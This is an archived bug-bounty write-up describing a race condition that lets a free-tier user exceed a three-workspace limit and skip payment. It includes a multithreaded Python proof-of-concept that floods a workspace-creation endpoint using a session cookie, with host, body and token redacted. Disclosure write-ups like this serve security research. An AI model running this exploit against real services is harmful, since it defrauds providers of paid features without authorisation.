# Race Condition About The User Version and Ignored

- **Source URL:** https://r0b0ts.medium.com/race-condition-about-the-user-version-and-ignored-c98fec642d1b?source=rss------bug_bounty-5
- **Fetched from:** https://web.archive.org/web/20260102205643/https://r0b0ts.medium.com/race-condition-about-the-user-version-and-ignored-c98fec642d1b
- **Fetched:** 2026-12-12
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/6902 (id 6902)
- **Method:** wayback-machine-snapshot readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
# Race Condition About The User Version and Ignored

Hello, it is r0b0ts.

In this story, I am going to talk about success story with race condition and ignored about it. I was so puzzled. So, I want to share about it.

As usually, I was interacting with the application. When I was checking about version authorization, I found that there are 3 different version. The versions are normal, premium, professional. For use the premium and professional version, user should pay extra money. I suddenly thought that “if Race Condition vulnerability exists, user can bypass payment process for using premium version?”. So, I tried to trigger Race Condition vulnerability.

First, normal version user only can make 3 workspace. If user want to use more workspace, user should pay about it.

As shown above request and response, if normal user already has 3 workspace, user can not make workspace and get 403 forbidden.

Then, I successfully trigger Race Condition with Burp-Suite extension Turbo-Intruder and I can get a lot of workspace. The response status 201 means that workspace was created successfully.

```
import threading
import requests, json
import time
try_making = 30
data = {"[request body]"}
headers = {'Content-Type': 'application/json; charset=utf-8'}
cookies = {'_dct': '[JWT token]'}
#request with credential
def making_workspace():
    global try_making, data, headers, cookies
    if try_making > 0:
        response = requests.post('https://vulnerable_host/workspace', data=json.dumps(data), headers=headers, cookies=cookies)
        print(response.text)
        try_making -= 1
        
#request with multithread            
def current_execution():
    for i in range(3):
        making_workspace()
        
#threading
thread1 = threading.Thread(target=current_execution)
thread2 = threading.Thread(target=current_execution)
thread3 = threading.Thread(target=current_execution)
thread4 = threading.Thread(target=current_execution)
thread5 = threading.Thread(target=current_execution)
thread6 = threading.Thread(target=current_execution)
thread7 = threading.Thread(target=current_execution)
thread8 = threading.Thread(target=current_execution)
thread9 = threading.Thread(target=current_execution)
#thread start
thread1.start()
thread2.start()
thread3.start()
thread4.start()
thread5.start()
thread6.start()
thread7.start()
thread8.start()
thread9.start()
#thread end
thread1.join()
thread2.join()
thread3.join()
thread4.join()
thread5.join()
thread6.join()
thread7.join()
thread8.join()
thread9.join()
print("Final remain trying: %d" % try_making)
```
The above code is POC code. I adjusted thread, try\_making value to successfully trigger. In order to keep secret, I erased the request payload.

For easy understanding the POC code, I added my picture. When I actually ran the code, the race window changes with each execution. So, I had to adjust the thread.

It is result of the POC code execution and successfully got a lot of workspace.

However, after I submitted report, I received like above picture :(

I am so sad about it and upset about the program that have not been notified in advance.
